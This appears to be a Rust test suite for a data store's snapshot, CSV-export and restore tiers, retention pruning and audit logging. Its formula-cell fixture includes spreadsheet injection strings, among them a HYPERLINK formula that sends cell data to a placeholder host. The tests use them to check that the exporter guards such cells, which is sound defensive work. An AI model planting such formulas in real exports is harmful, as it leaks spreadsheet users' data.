    assert_eq!(
        fixture.cell("thing", "full", "seen_at"),
        "2026-08-28T14:03:11.412Z"
    );
    assert_eq!(
        fixture.cell("thing", "full", "tags"),
        r#"["a,b","q't","[br]","","NULL","sp ace"]"#
    );
    assert_eq!(
        fixture.cell("thing", "empty", "name"),
        "",
        "an empty string is not a NULL"
    );
    assert_eq!(fixture.cell("thing", "empty", "tags"), "[]");
    assert_eq!(fixture.cell("thing", "nulls", "name"), "<NULL>");
    assert_eq!(fixture.cell("thing", "nulls", "tags"), "<NULL>");

    let digests = fixture.digests("thing");
    fixture.rematerialize();
    assert_eq!(
        fixture.digests("thing"),
        digests,
        "tier 2 and the replay disagree"
    );
}

/// Text cells a spreadsheet would run as a formula, a value that genuinely starts with a
/// single quote, non-ASCII text, and negative numbers, as `(id, name)` pairs. The `minus`
/// row also holds a negative `DECIMAL` and `BIGINT`.
const FORMULA_CELLS: &[(&str, &str)] = &[
    ("eq", "=1+2"),
    (
        "link",
        r#"=HYPERLINK("https://example.invalid/?d="&A2,"Open")"#,
    ),
    ("plus", "+1"),
    ("minus", "-x"),
    ("at", "@SUM(A1)"),
    ("tab", "\tx"),
    ("cr", "\rx"),
    ("quote", "'tis"),
    ("quoted_eq", "'=already"),
    ("lone_quote", "'"),
    ("accent", "José"),
    ("plain", "plain words"),
];

fn seed_formula_cells(fixture: &Fixture) {
    let dev = fixture.dev.clone();
    let ts = ts_offset_secs(-60);
    for (index, (id, name)) in FORMULA_CELLS.iter().enumerate() {
        let mut d = serde_json::json!({ "name": name });
        if *id == "minus" {
            d["copay_amount"] = "-12.34".into();
            d["count"] = "-5".into();
        }
        let n = u64::try_from(index).unwrap() + 1;
        fixture.append(&event(n, n, &ts, &dev, "thing", id, Some(&d.to_string())));
    }
}

/// `spec/protocol.md §5.1` — each CSV starts with a byte order mark, a text cell that
/// starts with a formula character or a single quote is written behind one more quote,
/// and a number is written as its digits whatever its sign.
#[test]
fn test_spec_5_1_csv_guards_formula_cells_and_starts_with_a_byte_order_mark() {
    let fixture = Fixture::open(TYPED_DDL);
    seed_formula_cells(&fixture);
    let snapshot = fixture.snapshot(jiff::Timestamp::now());

    let csv = fs::read_to_string(snapshot.dir.join("thing.csv")).unwrap();
    assert!(
        csv.starts_with("\u{feff}id,name,copay_amount,count,ok,filled_on,seen_at,tags\n"),
        "{csv:?}"
    );
    for line in [
        "\neq,'=1+2,",
        "\nlink,\"'=HYPERLINK(\"\"https://example.invalid/?d=\"\"&A2,\"\"Open\"\")\",",
        "\nplus,'+1,",
        "\nminus,'-x,-12.34,-5,",
        "\nat,'@SUM(A1),",
        "\ntab,'\tx,",
        "\ncr,\"'\rx\",",
        "\nquote,''tis,",
        "\nquoted_eq,''=already,",
        "\nlone_quote,'',",
        "\naccent,José,",
        "\nplain,plain words,",
    ] {
        assert!(csv.contains(line), "{line:?} not in {csv:?}");
    }

    let manifest: serde_json::Value = serde_json::from_str(
        &fs::read_to_string(snapshot.dir.join(snapshot::MANIFEST_FILE)).unwrap(),
    )
    .unwrap();
    assert_eq!(manifest["csv_format"], 2);
}

/// `spec/protocol.md §5.3` tier 2 — the reader removes the byte order mark and exactly the
/// one quote the writer added, so every value comes back as it was in the log.
#[test]
fn test_spec_5_3_tier2_removes_the_formula_guard_and_the_byte_order_mark() {
    let fixture = Fixture::open(TYPED_DDL);
    seed_formula_cells(&fixture);
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    flip_byte(&snapshot.dir.join("thing.sqlite"));

    let (mut fixture, restored) = fixture.reopen_restoring(TYPED_DDL);
    assert_eq!(restored.tier, Tier::Csv, "{restored:?}");
    for (id, name) in FORMULA_CELLS {
        assert_eq!(fixture.cell("thing", id, "name"), *name, "row {id}");
    }
    assert_eq!(fixture.cell("thing", "minus", "copay_amount"), "-12.34");
    assert_eq!(fixture.cell("thing", "minus", "count"), "-5");

    let digests = fixture.digests("thing");
    fixture.rematerialize();
    assert_eq!(
        fixture.digests("thing"),
        digests,
        "tier 2 and the replay disagree"
    );
}

/// Rewrites a snapshot's `thing.csv` and its manifest by hand, keeping the checksum right,
/// and breaks the SQLite file so the restore has to read the CSV.
fn rewrite_csv_tier(dir: &std::path::Path, csv: &str, csv_format: Option<u32>) {
    fs::write(dir.join("thing.csv"), csv).unwrap();
    let path = dir.join(snapshot::MANIFEST_FILE);
    let mut manifest: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
    let object = manifest.as_object_mut().unwrap();
    match csv_format {
        Some(number) => object.insert("csv_format".to_owned(), number.into()),
        None => object.remove("csv_format"),
    };
    manifest["tables"][0]["csv_sha256"] = common::sha256_hex(csv).into();
    fs::write(&path, serde_json::to_string_pretty(&manifest).unwrap()).unwrap();
    flip_byte(&dir.join("thing.sqlite"));
}

/// `spec/protocol.md §5.3` — a snapshot written before `csv_format` existed has no byte
/// order mark and no guard, and tier 2 reads every cell of it exactly as stored.
#[test]
fn test_spec_5_3_tier2_reads_a_snapshot_without_csv_format_unchanged() {
    let fixture = Fixture::open(TYPED_DDL);
    let dev = fixture.dev.clone();
    let ts = ts_offset_secs(-60);
    fixture.append(&event(
        1,
        1,
        &ts,
        &dev,
        "thing",
        "old",
        Some(r#"{"name":"'=kept","count":"-5"}"#),
    ));
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    rewrite_csv_tier(
        &snapshot.dir,
        "id,name,copay_amount,count,ok,filled_on,seen_at,tags\nold,'=kept,,-5,,,,\n",
        None,
    );

    let (mut fixture, restored) = fixture.reopen_restoring(TYPED_DDL);
    assert_eq!(restored.tier, Tier::Csv, "{restored:?}");
    assert_eq!(fixture.cell("thing", "old", "name"), "'=kept");
    assert_eq!(fixture.cell("thing", "old", "count"), "-5");

    let digests = fixture.digests("thing");
    fixture.rematerialize();
    assert_eq!(
        fixture.digests("thing"),
        digests,
        "tier 2 and the replay disagree"
    );
}

/// `spec/protocol.md §5.3` — a `csv_format` this build does not know is not guessed at:
/// tier 2 is skipped as unreadable and the replay builds the tables.
#[test]
fn test_spec_5_3_an_unknown_csv_format_is_not_read() {
    let fixture = Fixture::open(TYPED_DDL);
    let dev = fixture.dev.clone();
    let ts = ts_offset_secs(-60);
    fixture.append(&event(
        1,
        1,
        &ts,
        &dev,
        "thing",
        "a",
        Some(r#"{"name":"=1+2"}"#),
    ));
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    rewrite_csv_tier(
        &snapshot.dir,
        "id,name,copay_amount,count,ok,filled_on,seen_at,tags\na,'=1+2,,,,,,\n",
        Some(99),
    );

    let (fixture, restored) = fixture.reopen_restoring(TYPED_DDL);
    assert_eq!(restored.tier, Tier::Replay, "{restored:?}");
    assert_eq!(restored.skipped[1].tier, Tier::Csv, "{restored:?}");
    assert!(
        matches!(
            &restored.skipped[1].reason,
            SkipReason::ManifestUnreadable { problem } if problem.contains("csv_format 99")
        ),
        "{restored:?}"
    );
    assert_eq!(fixture.cell("thing", "a", "name"), "=1+2");
}

// ---------------------------------------------------------------------------------------
// §5.4 — retention
// ---------------------------------------------------------------------------------------

/// `spec/protocol.md §5.4` — expired snapshots go, the oldest never does, and snapshot
/// retention may not exceed log retention.
#[test]
fn test_spec_5_4_never_prunes_oldest() {
    let dir = tempfile::tempdir().unwrap();
    let ids = [
        "2024-W01-aaaaaaaa-1",
        "2024-W10-aaaaaaaa-2",
        "2025-W01-aaaaaaaa-3",
        "2026-W35-aaaaaaaa-4",
    ];
    for id in ids {
        fs::create_dir_all(dir.path().join(id)).unwrap();
    }
    // Things that are not snapshots are left alone.
    fs::create_dir_all(dir.path().join("2024-W02-aaaaaaaa-9.part")).unwrap();
    fs::write(dir.path().join("README.txt"), "not a snapshot").unwrap();

    let now = at("2026-09-02T00:00:00Z");
    let pruned = snapshot::prune(dir.path(), now, &Retention::default()).unwrap();
    let names = |ids: &[store::SnapshotId]| ids.iter().map(ToString::to_string).collect::<Vec<_>>();
    assert_eq!(
        names(&pruned.removed),
        vec!["2024-W10-aaaaaaaa-2", "2025-W01-aaaaaaaa-3"]
    );
    assert_eq!(
        names(&pruned.kept),
        vec!["2024-W01-aaaaaaaa-1", "2026-W35-aaaaaaaa-4"]
    );
    assert!(
        dir.path().join("2024-W01-aaaaaaaa-1").is_dir(),
        "the oldest must survive"
    );
    assert!(!dir.path().join("2025-W01-aaaaaaaa-3").exists());
    assert!(dir.path().join("2024-W02-aaaaaaaa-9.part").is_dir());
    assert!(dir.path().join("README.txt").is_file());

    // A second run finds nothing to do, and the oldest still stands whatever the setting.
    let again = snapshot::prune(
        dir.path(),
        now,
        &Retention {
            snapshot_days: 0,
            log: LogRetention::Forever,
        },
    )
    .unwrap();
    assert_eq!(names(&again.removed), vec!["2026-W35-aaaaaaaa-4"]);
    assert_eq!(names(&again.kept), vec!["2024-W01-aaaaaaaa-1"]);
    let last = snapshot::prune(
        dir.path(),
        now,
        &Retention {
            snapshot_days: 0,
            log: LogRetention::Forever,
        },
    )
    .unwrap();
    assert!(last.removed.is_empty());
    assert_eq!(names(&last.kept), vec!["2024-W01-aaaaaaaa-1"]);

    // The assertion `pv/1` can never trip, tripped.
    let error = snapshot::prune(
        dir.path(),
        now,
        &Retention {
            snapshot_days: 365,
            log: LogRetention::Days(30),
        },
    )
    .unwrap_err();
    assert!(error.to_string().contains("§5.4"), "{error}");
    assert!(
        dir.path().join("2024-W01-aaaaaaaa-1").is_dir(),
        "a refused prune deletes nothing"
    );
}

// ---------------------------------------------------------------------------------------
// Where the tier lives
// ---------------------------------------------------------------------------------------

/// `§5.3` "MUST record which tier succeeded" — on the store, in `local/state.jsonl`, in
/// `v_health`, through `Node::restore_tier`, and as bounded `sys_audit` rows.
#[test]
fn test_restore_reports_tier_used() {
    let root = tempfile::tempdir().unwrap();
    let mut node = Node::open(root.path()).unwrap();
    let snapshot = node.snapshot("_sys").unwrap();

    // Tier 1: the store, the local record, the view, the accessor.
    let restored = node.restore("_sys").unwrap();
    assert_eq!(restored.tier, Tier::Sqlite, "{restored:?}");
    assert_eq!(node.restore_tier("_sys"), Some(Tier::Sqlite));
    let state = State::load(&node.paths().local_state()).unwrap();
    let record = state
        .get("_sys")
        .unwrap()
        .materialized
        .restore
        .clone()
        .unwrap();
    assert_eq!(record.tier, Tier::Sqlite);
    assert_eq!(
        record.snapshot.as_deref(),
        Some(snapshot.id.to_string().as_str())
    );
    let (tier, snapshot_id, age, log_bytes): (i32, Option<String>, Option<i64>, i64) = node
        .store()
        .conn()
        .query_row(
            "SELECT restore_tier, snapshot_id, snapshot_age_days, log_bytes FROM v_health WHERE app_id = '_sys'",
            [],
            |row| Ok((row.get(0)?, row.get(1)?, row.get(2)?, row.get(3)?)),
        )
        .unwrap();
    assert_eq!(tier, 1);
    assert_eq!(
        snapshot_id.as_deref(),
        Some(snapshot.id.to_string().as_str())
    );
    assert_eq!(age, Some(0), "the snapshot was taken just now");
    assert!(log_bytes > 0);
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE kind LIKE 'restore.%'"
        ),
        0,
        "tier 1 is not audited"
    );

    // Tier 2: audited once, however many times it recurs.
    flip_byte(&snapshot.dir.join("sys_device.sqlite"));
    assert_eq!(node.restore("_sys").unwrap().tier, Tier::Csv);
    assert_eq!(node.restore("_sys").unwrap().tier, Tier::Csv);
    assert_eq!(node.restore_tier("_sys"), Some(Tier::Csv));
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE kind = 'restore.tier2' AND severity = 'warn'"
        ),
        1
    );
    assert_eq!(
        count(
            &node,
            "SELECT restore_tier FROM v_health WHERE app_id = '_sys'"
        ),
        2
    );

    // Tier 3, unexpectedly: an alert (§3.10), once.
    flip_byte(&snapshot.dir.join("sys_device.csv"));
    let restored = node.restore("_sys").unwrap();
    assert_eq!(restored.tier, Tier::Replay);
    assert!(restored.unexpected(), "{restored:?}");
    assert_eq!(node.restore("_sys").unwrap().tier, Tier::Replay);
    let (alerts, subject): (i64, String) = node
        .store()
        .conn()
        .query_row(
            "SELECT count(*), min(subject) FROM sys_audit WHERE kind = 'restore.tier3' AND severity = 'alert'",
            [],
            |row| Ok((row.get(0)?, row.get(1)?)),
        )
        .unwrap();
    assert_eq!(alerts, 1);
    assert_eq!(
        subject,
        snapshot.id.to_string(),
        "§3.10: the subject is the snapshot"
    );
    assert_eq!(
        count(
            &node,
            "SELECT restore_tier FROM v_health WHERE app_id = '_sys'"
        ),
        3
    );

    // And a restart carries the record over without rebuilding.
    drop(node);
    let node = Node::open(root.path()).unwrap();
    assert_eq!(node.restore_tier("_sys"), Some(Tier::Replay));
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE kind LIKE 'restore.%'"
        ),
        2,
        "a restart re-audited nothing"
    );

    // Nothing is loaded for any other app yet, and that is an error rather than a shrug.
    assert!(matches!(
        Node::open(tempfile::tempdir().unwrap().path())
            .unwrap()
            .snapshot("hello"),
        Err(Error::AppNotLoaded { .. })
    ));
}

/// `cache/` deleted, a snapshot present: the reopen is a tier-1 restore — for `_sys`
/// through `Node::open`, and for an app store through the loader's two calls — and it
/// leaves `cache/` holding exactly the database, no `.wal` and no temp directory.
#[test]
fn test_reopen_restores_from_tier1_after_cache_deleted() {
    // `_sys`.
    let root = tempfile::tempdir().unwrap();
    {
        let mut node = Node::open(root.path()).unwrap();
        node.snapshot("_sys").unwrap();
    }
    fs::remove_dir_all(root.path().join("cache")).unwrap();
    let node = Node::open(root.path()).unwrap();
    let restored = node.store().restored().unwrap();
    assert_eq!(restored.tier, Tier::Sqlite, "{restored:?}");
    assert_eq!(count(&node, "SELECT count(*) FROM sys_device"), 1);
    assert_eq!(
        count(&node, "SELECT count(*) FROM sys_snapshot"),
        1,
        "the tail carried the snapshot's own row"
    );
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE kind = 'restore.tier3'"
        ),
        0,
        "not rebuilt from scratch"
    );
    assert_eq!(
        files_in(&root.path().join("cache")),
        BTreeSet::from(["_sys.sqlite".to_owned()])
    );
    drop(node);

    // An app store, with `local/` kept so the recorded watermark is the trap under test.
    let mut fixture = Fixture::open_in(root, HELLO_DDL);
    seed_hello(&fixture);
    fixture.rematerialize();
    let before = fixture.digests("profile");
    fixture.snapshot(jiff::Timestamp::now());
    let mut state = State::load(&fixture.node.paths().local_state()).unwrap();
    fixture.store.save_to(&mut state);
    state.flush().unwrap();
    let root = fixture.release();
    fs::remove_dir_all(root.path().join("cache")).unwrap();

    let node = Node::open(root.path()).unwrap();
    let state = State::load(&node.paths().local_state()).unwrap();
    let (_log, _) = AppLog::open(node.paths(), APP, node.id(), Durability::Os, &state).unwrap();
    let mut store = Store::open(node.paths(), APP, HELLO_DDL).unwrap();
    store.restore_watermark(state.get(APP).unwrap().materialized.clone());
    assert!(
        store.refresh(&store::cutoff_now()).unwrap(),
        "a fresh cache must rebuild"
    );
    assert_eq!(store.restored().unwrap().tier, Tier::Sqlite);
    let fixture = Fixture {
        root,
        node,
        store,
        dev: String::new(),
    };
    assert_eq!(fixture.digests("profile"), before);
    assert_eq!(
        files_in(&fixture.root.path().join("cache")),
        BTreeSet::from(["_sys.sqlite".to_owned(), "hello.sqlite".to_owned()])
    );
}

/// `docs/backup-and-restore.md §3` — a node started against logs with no snapshot and no
/// cache says "I rebuilt from scratch" once, as the `restore.tier3` alert; a first run,
/// whose only events it wrote itself, does not.
#[test]
fn test_rebuilt_from_scratch_is_alerted_once() {
    let root = tempfile::tempdir().unwrap();
    let node = Node::open(root.path()).unwrap();
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE severity = 'alert'"
        ),
        0,
        "a first run alerts nothing"
    );
    drop(node);

    fs::remove_dir_all(root.path().join("cache")).unwrap();
    fs::remove_dir_all(root.path().join("local")).unwrap();
    // The alert is itself an event, so the tables were refreshed once more after it and
    // `restored()` describes that second, ordinary rebuild; the audit row is the evidence.
    let node = Node::open(root.path()).unwrap();
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE kind = 'restore.tier3' AND severity = 'alert'"
        ),
        1
    );
    drop(node);

    let node = Node::open(root.path()).unwrap();
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_audit WHERE kind = 'restore.tier3'"
        ),
        1,
        "alerted again on an ordinary restart"
    );
}

// ---------------------------------------------------------------------------------------
// §3.9, cli §7, §3.6 — the index row, verify, the policy, maintenance
// ---------------------------------------------------------------------------------------

/// `spec/data-dictionary.md §3.9` — a snapshot is indexed by an event like any other,
/// with `§2.1`'s encodings, and materializes into `sys_snapshot`.
#[test]
fn test_spec_3_9_snapshot_row_is_an_event() {
    let root = tempfile::tempdir().unwrap();
    let mut node = Node::open(root.path()).unwrap();
    let snapshot = node.snapshot("_sys").unwrap();

    let raw = fs::read_to_string(node.paths().app_log("_sys", node.id())).unwrap();
    let lines: Vec<serde_json::Value> = raw
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(
        lines.len(),
        6,
        "identity founding, then the index row and its audit"
    );
    let row = &lines[4];
    assert_eq!(row["tbl"], "sys_snapshot");
    assert_eq!(row["id"], snapshot.id.to_string());
    assert_eq!(row["d"]["app_id"], "_sys");
    assert_eq!(row["d"]["hi_lam"], "4", "§2.1: BIGINT as a string");
    assert_eq!(row["d"]["bytes"], snapshot.bytes.to_string());
    assert_eq!(row["d"]["created_by"], node.id().as_str());
    assert!(
        row["d"]["row_counts"]
            .as_str()
            .unwrap()
            .contains("\"sys_device\":1")
    );
    assert!(row["d"].get("verified_at").is_none());
    assert_eq!(lines[5]["tbl"], "sys_audit");
    assert_eq!(lines[5]["d"]["kind"], "snapshot.created");
    assert_eq!(lines[5]["d"]["subject"], snapshot.id.to_string());
    assert_eq!(lines[4]["ts"], lines[5]["ts"], "one batch, one instant");

    assert!(node.refresh().unwrap());
    let (hi_lam, created_by): (i64, String) = node
        .store()
        .conn()
        .query_row("SELECT hi_lam, created_by FROM sys_snapshot", [], |row| {
            Ok((row.get(0)?, row.get(1)?))
        })
        .unwrap();
    assert_eq!(hi_lam, 4);
    assert_eq!(created_by, node.id().as_str());
}

/// `spec/cli.md §7` `--verify` — checksums recomputed against the manifest; a flipped byte
/// is named, and a clean pass re-asserts the row with `verified_at`.
#[test]
fn test_spec_cli_7_verify_detects_a_flipped_byte() {
    let root = tempfile::tempdir().unwrap();
    let mut node = Node::open(root.path()).unwrap();
    let snapshot = node.snapshot("_sys").unwrap();

    let clean = node.verify_snapshot("_sys", &snapshot.id).unwrap();
    assert!(clean.ok());
    assert_eq!(clean.tables.len(), snapshot.manifest.tables.len());
    node.refresh().unwrap();
    assert_eq!(
        count(
            &node,
            "SELECT count(*) FROM sys_snapshot WHERE verified_at IS NOT NULL"
        ),
        1
    );

    flip_byte(&snapshot.dir.join("sys_app.csv"));
    let dirty = node.verify_snapshot("_sys", &snapshot.id).unwrap();
    assert!(!dirty.ok());
    let bad: Vec<&str> = dirty
        .tables
        .iter()
        .filter(|t| !(t.sqlite_ok && t.csv_ok))
        .map(|t| t.name.as_str())
        .collect();
    assert_eq!(bad, vec!["sys_app"]);
    let check = dirty.tables.iter().find(|t| t.name == "sys_app").unwrap();
    assert!(check.sqlite_ok && !check.csv_ok);

    // A missing file is a mismatch too, not a crash.
    fs::remove_file(snapshot.dir.join("sys_app.sqlite")).unwrap();
    assert!(!node.verify_snapshot("_sys", &snapshot.id).unwrap().ok());
}

/// `spec/data-dictionary.md §3.6` — the three `snapshot.*` keys come from `sys_setting`,
/// JSON-encoded scalars, with the dictionary's defaults.
#[test]
fn test_spec_3_6_snapshot_policy_reads_sys_setting() {
    let root = tempfile::tempdir().unwrap();
    let node = Node::open(root.path()).unwrap();
    let policy = node.snapshot_policy().unwrap();
    assert_eq!(
        (
            policy.retention_days,
            policy.interval_days,
            policy.min_events
        ),
        (365, 7, 100)
    );
    let dev = node.id().as_str().to_owned();
    let log = node.paths().app_log("_sys", node.id());
    drop(node);

    let ts = ts_offset_secs(-10);
    for (seq, key, value) in [
        (3, "snapshot.retention_days", "30"),
        (4, "snapshot.interval_days", "\"1\""),
        (5, "snapshot.min_events", "5"),
    ] {
        let d = serde_json::json!({ "value": value, "updated_at": ts }).to_string();
        hand_append(
            &log,
            &format!(
                r#"{{"seq":{seq},"lam":{seq},"ts":"{ts}","dev":"{dev}","app":"_sys","op":"put","tbl":"sys_setting","id":"{key}","d":{d}}}"#
            ),
            "\n",
        );
    }
    let node = Node::open(root.path()).unwrap();
    let policy = node.snapshot_policy().unwrap();
    assert_eq!(
        (
            policy.retention_days,
            policy.interval_days,
            policy.min_events
        ),
        (30, 1, 5)
    );
    assert_eq!(policy.retention().snapshot_days, 30);
}

/// The weekly schedule as API — due by interval or by event count, whichever first, with
/// retention applied after. The node's daily pass and `privatium maintain` both read it.
#[test]
fn test_weekly_snapshot_is_due_by_interval_or_events() {
    let root = tempfile::tempdir().unwrap();
    let mut node = Node::open(root.path()).unwrap();
    let now = jiff::Timestamp::now();

    let first = node.maintain("_sys", now).unwrap();
    let snapshot = first
        .snapshot
        .expect("no snapshot yet, and events exist: due");
    assert!(first.pruned.removed.is_empty());

    let same_week = node
        .maintain("_sys", now + jiff::SignedDuration::from_hours(1))
        .unwrap();
    assert!(same_week.snapshot.is_none(), "nothing due an hour later");

    let later = node
        .maintain("_sys", now + jiff::SignedDuration::from_hours(24 * 8))
        .unwrap();
    let next = later.snapshot.expect("eight days later: due by interval");
    assert_ne!(next.id, snapshot.id);
    assert!(
        next.manifest.hi_lam > snapshot.manifest.hi_lam,
        "the second saw the first's index row"
    );

    assert!(matches!(
        node.maintain("hello", now),
        Err(Error::AppNotLoaded { .. })
    ));
}

/// `spec/protocol.md §5` — a snapshot is decided at one moment and read and written at
/// another: the job taken from the store names the log as it stood, a length per
/// segment, and what lands in the log afterwards — a request served while the node's
/// lock was released — is neither in its files nor in its marks. The same steps through
/// the node record the row once written, and a `.part` never survives.
#[test]
fn test_spec_5_snapshot_job_describes_the_moment_it_was_read() {
    let mut fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let job = fixture
        .store
        .snapshot_job(fixture.node.id(), at("2026-08-30T03:00:00Z"))
        .unwrap();
    let id: snapshot::SnapshotId = format!("2026-W35-{}-3", fixture.dev).parse().unwrap();
    assert_eq!(job.slug(), APP);
    assert_eq!(job.segments().len(), 1);
    assert_eq!(
        job.segments()[0].1,
        fs::metadata(fixture.log_path()).unwrap().len(),
        "the job holds the log's length now"
    );
    // The log grows while the job is unwritten: `a` is amended, `c` comes and goes.
    tail_hello(&fixture);
    fixture.rematerialize();
    assert_eq!(
        fixture.cell("profile", "a", "display_name"),
        "Amended",
        "the tail is in the tables"
    );

    let snapshot = job.write().unwrap();
    assert_eq!(snapshot.id, id);
    assert_eq!(snapshot.manifest.hi_lam, 3);
    assert_eq!(snapshot.manifest.hi_seq[&fixture.dev], 3);
    assert_eq!(snapshot.manifest.tables[0].rows, 1, "a; b was deleted");
    let csv = fs::read_to_string(snapshot.dir.join("profile.csv")).unwrap();
    assert!(
        csv.contains("Gabriel") && !csv.contains("Amended"),
        "the files describe the moment the job was read: {csv}"
    );
    assert!(snapshot.dir.join(snapshot::MANIFEST_FILE).is_file());
    assert!(
        !fixture.snap_dir().join(format!("{id}.part")).exists(),
        "the part directory was renamed away"
    );

    // Through the node: decide and read, write, record.
    let now = jiff::Timestamp::now();
    let job = fixture
        .node
        .snapshot_due("_sys", now)
        .unwrap()
        .expect("events and no snapshot: due");
    let written = job.write().unwrap();
    fixture.node.record_snapshot(&written).unwrap();
    // The row is an event in `_sys`; the tables see it on the next refresh.
    fixture.node.refresh().unwrap();
    assert!(common::sys_row(&fixture.node, "sys_snapshot", &written.id.to_string()).is_some());
    assert!(
        fixture.node.snapshot_due("_sys", now).unwrap().is_none(),
        "nothing due a moment later"
    );
}

/// `spec/protocol.md §5` — the log grows while a snapshot is being read and written:
/// the job runs on another thread with no lock at all, the appends go on beside it,
/// and the snapshot describes the log as it stood when the job was taken.
#[test]
fn test_spec_5_snapshot_writes_while_the_log_grows() {
    let fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    let job = fixture
        .store
        .snapshot_job(fixture.node.id(), at("2026-08-30T03:00:00Z"))
        .unwrap();
    let writer = std::thread::spawn(move || job.write());
    let dev = fixture.dev.clone();
    let ts = ts_offset_secs(-10);
    for n in 4..=200u64 {
        fixture.append(&event(
            n,
            n,
            &ts,
            &dev,
            "profile",
            &format!("row-{n}"),
            Some(r#"{"display_name":"later"}"#),
        ));
    }
    let snapshot = writer.join().unwrap().unwrap();
    assert_eq!(snapshot.manifest.hi_seq[&fixture.dev], 3);
    assert_eq!(snapshot.manifest.hi_lam, 3);
    assert_eq!(snapshot.manifest.tables[0].rows, 1);
    assert_eq!(
        fs::read_to_string(fixture.log_path())
            .unwrap()
            .lines()
            .count(),
        200,
        "every append landed while the snapshot was written"
    );
    assert!(snapshot::verify(&snapshot.dir).unwrap().ok());
}

/// `spec/app-contract.md §7` — a snapshot is written while an app's read-only connection
/// is open on the same cache, and the connection sees nothing of it: the file is written
/// from the log, not from the tables, and the store needs no window to do it.
#[test]
fn test_spec_app_contract_7_snapshot_needs_no_window() {
    let mut fixture = Fixture::open(HELLO_DDL);
    seed_hello(&fixture);
    fixture.rematerialize();
    let app = fixture.store.app_conn().unwrap();
    let before: i64 = app
        .query_row("SELECT count(*) FROM profile", [], |row| row.get(0))
        .unwrap();
    let snapshot = fixture.snapshot(jiff::Timestamp::now());
    assert_eq!(snapshot.manifest.tables[0].rows, 1);
    let after: i64 = app
        .query_row("SELECT count(*) FROM profile", [], |row| row.get(0))
        .unwrap();
    assert_eq!(before, after);
    // The per-table file is a database of its own that any SQLite tool opens.
    let file = rusqlite::Connection::open_with_flags(
        snapshot.dir.join("profile.sqlite"),
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY,
    )
    .unwrap();
    let name: String = file
        .query_row(
            "SELECT display_name FROM profile WHERE id = 'a'",
            [],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(name, "Gabriel");
}
